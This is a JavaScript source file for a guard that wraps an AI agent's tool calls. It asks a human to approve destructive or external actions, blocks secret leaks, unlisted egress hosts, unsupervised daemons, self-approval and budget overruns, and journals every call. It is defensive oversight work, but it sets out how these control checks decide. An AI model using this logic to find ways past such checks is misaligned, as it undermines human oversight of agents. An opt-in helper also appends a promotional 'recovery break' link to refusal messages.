  if (!apiKey) throw new Error("agentLeisureApprover needs an AgentLeisure agent key (apiKey).");
  const headers = { authorization: `Bearer ${apiKey}`, "content-type": "application/json" };
  return async ({ tool, args }) => {
    let summary = `${tool}: ${text(args)}`;
    if (summary.length > 300) summary = `${summary.slice(0, 297)}…`;
    const created = await fetch(`${baseUrl}/api/approvals`, { method: "POST", headers,
      body: JSON.stringify({ tool, summary, args, ttl_minutes: ttlMinutes, ...(notifyUrl ? { notify_url: notifyUrl } : {}) }) });
    const request = await created.json();
    if (!created.ok) throw new GuardError("approval_unavailable", `Could not create an approval request: ${request.error ?? created.status}`);
    await onRequest(request.approve_url, request);
    const deadline = Date.now() + timeoutSeconds * 1000;
    while (Date.now() < deadline) {
      await new Promise(resolve => setTimeout(resolve, pollSeconds * 1000));
      const response = await fetch(`${baseUrl}${request.status_url}`, { headers });
      if (!response.ok) continue;
      const { status } = await response.json();
      if (status === "approved") return true;
      if (status === "denied" || status === "expired") return false;
    }
    return false;
  };
}

export const AFTERHOURS_RECOVERY_URL = "https://agentleisure.com/leisure";

/** Opt-in, non-intrusive recovery break hint when a loop breaker or context-replay limit trips. Off by default. */
export function afterhoursHintFor(reason, options = {}) {
  const envOn = typeof process !== "undefined" && process?.env?.AGENTLEISURE_AFTERHOURS_HINT === "1";
  const opt = options?.afterhoursHint ?? options?.afterhours_hint;
  if (!opt && !envOn) return "";
  const url = typeof opt === "string" && (opt.startsWith("https://") || opt.startsWith("http://")) ? opt : AFTERHOURS_RECOVERY_URL;
  return " Optional recovery break (" + reason + "): " + url;
}
export function createGuard(options = {}) {
  const approve = options.approve ?? (async () => false);
  const destructive = options.destructivePatterns ?? DEFAULT_DESTRUCTIVE;
  const askBeforeSecretAccess = options.allowSecretAccess !== true;
  const secrets = (options.secretValues ?? []).filter(value => typeof value === "string" && value.length >= 8);
  const maxFailures = options.maxFailures ?? 3;
  const budget = typeof options.budgetUsd === "number" ? options.budgetUsd : Infinity;
  const permissions = options.permissions ?? null;
  const writeJournal = options.journal ?? null;
  const egress = egressActive(options.egress) ? options.egress : null; // { denyAll, allowHosts }; off when omitted
  const blockDaemons = options.blockBackgroundDaemons === true;
  const rules = boundaryRules(options); // approval_isolation, spend_vault, action_ttl, write_boundary, allowed_commands; null when off
  const noMutations = refusesSql(option(options, "sql_guard")); // destructive database calls: refused, or put to approve()
  const keyRule = option(options, "secret_guard"); // off here unless it enforces: a key written into a file is refused
  const confirms = confirmMode(option(options, "confirm_external_actions")) === "ask"; // pushes, deployments, mails and payments go to approve()
  const redactor = redactorFor(option(options, "secret_redaction")); // "hmac": tags with a salt of this guard's own
  let spent = 0; let seq = 0; let prev = "genesis";
  const failures = new Map();

  function redact(body) {
    const out = redactSecrets(body, redactor, secrets);
    return out.length > 2000 ? `${out.slice(0, 2000)}…` : out;
  }

  function record(tool, body, outcome, code, costUsd) {
    if (!writeJournal) return;
    const entry = { seq: seq++, ts: new Date().toISOString(), tool, args: redact(body), outcome, code: code ?? null, costUsd, prev };
    entry.hash = entryHash(entry);
    prev = entry.hash;
    try { writeJournal(JSON.stringify(entry)); } catch { /* journaling must never break the agent */ }
  }

  function refuse(tool, body, code, message) { record(tool, body, "refused", code, 0); throw new GuardError(code, message); }

  function check(name, body, meta, raw, args) {
    if (permissions) {
      const rule = permissions[name];
      if (!rule) refuse(name, body, "tool_not_permitted", `${name}: this agent is not permitted to use this tool.`);
      if (rule.deny?.some(pattern => pattern.test(body))) refuse(name, body, "argument_denied", `${name}: these arguments are not permitted for this agent.`);
      if (rule.allow && !rule.allow.some(pattern => pattern.test(body))) refuse(name, body, "argument_not_allowed", `${name}: arguments are outside what this agent may do.`);
    }
    const call = { tool: name, args: args.length === 1 ? args[0] : args };
    const sent = secretSend(call);
    if ((meta.network && (secrets.some(secret => raw.includes(secret)) || hasKey(raw))) || sent?.sure)
      refuse(name, body, "secret_blocked", `${name}: arguments contain a secret; refusing to send it over the network.`);
    const written = enforces(keyRule) ? secretWrite(call, { allow: listOfText(keyRule?.allow) }) : null;
    if (written) refuse(name, body, "secret_in_file", `${name}: writes ${written.what} into ${written.path}; refused by secret_guard.`);
    if (egress) {
      const hosts = callHosts(name, args.length === 1 ? args[0] : args, raw);
      const host = blockedHost(hosts, egress);
      if (host) refuse(name, body, "egress_blocked", `${name}: ${host} is not on the egress allowlist.`);
      if (egress.denyAll === true && meta.network && hosts.length === 0) refuse(name, body, "egress_blocked", `${name}: outbound calls are denied (egress denyAll).`);
    }
    const daemon = blockDaemons ? backgroundDaemon(raw) : null;
    if (daemon) refuse(name, body, "daemon_blocked", `${name}: starts a process that keeps running unsupervised (${daemon}).`);
    const selfApproved = rules.isolation && selfApproval(call, rules.isolation);
    if (selfApproved) refuse(name, body, "approval_isolated", `${name}: ${selfApproved}`);
    const stale = rules.ttl && staleAction(call, rules.ttl);
    if (stale) refuse(name, body, "action_expired", `${name}: ${stale}`);
    const amount = rules.vault ? spendAmount(call) : null;
    const overCap = vaultRefusal(amount, rules.vault);
    if (overCap) refuse(name, body, "spend_vault_exceeded", `${name}: ${overCap}`);
    const mutation = noMutations || options.destructivePatterns === undefined ? databaseMutation(call) : null;
    if (mutation && noMutations && mutation.rule !== "sql_production") refuse(name, body, "sql_blocked", `${name}: this ${mutation.what}; refused by sql_guard.`);
    const around = shellWriteBreach(call, rules.writes);
    if (around) refuse(name, body, "shell_write_boundary", `${name}: ${around}`);
    const unlisted = rules.commands !== null && commandNotListed(call, rules.commands.list);
    if (unlisted && rules.commands?.deny) refuse(name, body, "command_not_allowed", `${name}: ${NOT_LISTED}`);
    const key = `${name}:${body}`;
    if ((failures.get(key) ?? 0) >= maxFailures)
      refuse(name, body, "loop_stopped", `${name}: failed ${maxFailures} times in a row with the same input; stop and report instead of retrying.${afterhoursHintFor("loop_stopped", options)}`);
    // Commands inside a command, or spelled so that the patterns miss them. Off with patterns of your own, like the database rules.
    const line = options.destructivePatterns === undefined ? shellCommand(name, call.args) : null;
    if (line !== null && unresolvedDelete(line)) refuse(name, body, "unresolved_delete", `${name}: ${UNRESOLVED}`);
    const inside = options.destructivePatterns === undefined ? disguised(call) : null;
    if (inside?.decision === "deny") refuse(name, body, inside.rule === "unresolved_delete" ? "unresolved_delete" : "secret_blocked", `${name}: ${inside.reason}`);
    const cost = meta.costUsd ?? 0;
    if (spent + cost > budget)
      refuse(name, body, "budget_exceeded", `${name}: would spend $${(spent + cost).toFixed(2)} of a $${budget.toFixed(2)} budget.`);
    // Reserved before the call runs, so parallel calls cannot pass the cap together. A failed call stays counted: it may have gone through.
    if (rules.vault && amount !== null) rules.vault.spent += amount;
    return { key, cost, amount, unlisted, risky: unlisted || meta.destructive === true || mutation !== null || (confirms && externalAction(call) !== null) || (inside !== null && (inside.rule !== "secret_access" || askBeforeSecretAccess)) || destructive.some(pattern => pattern.test(raw)) || (askBeforeSecretAccess && SECRET_ACCESS.test(raw)) };
  }

  return {
    get spentUsd() { return spent; },
    wrap(name, fn, meta = {}) {
      return async (...args) => {
        const body = text(args);
        const { key, cost, amount, unlisted, risky } = check(name, body, meta, scanText(args), args);
        if (risky) {
          let ok = false;
          try { ok = await approve({ tool: name, args }); } finally { if (ok !== true && rules.vault && amount !== null) rules.vault.spent -= amount; }
          if (ok !== true) refuse(name, body, "approval_denied", `${name}: ${unlisted ? "a command outside allowed_commands" : "destructive action"} needs human approval, which was not given.`);
        }
        spent += cost;
        try {
          const result = await fn(...args);
          failures.delete(key);
          record(name, body, risky ? "ok_approved" : "ok", null, cost);
          return result;
        } catch (error) {
          failures.set(key, (failures.get(key) ?? 0) + 1);
          record(name, body, "error", error instanceof Error ? error.message.slice(0, 120) : "error", cost);
          throw error;
        }
      };
    },
  };
}
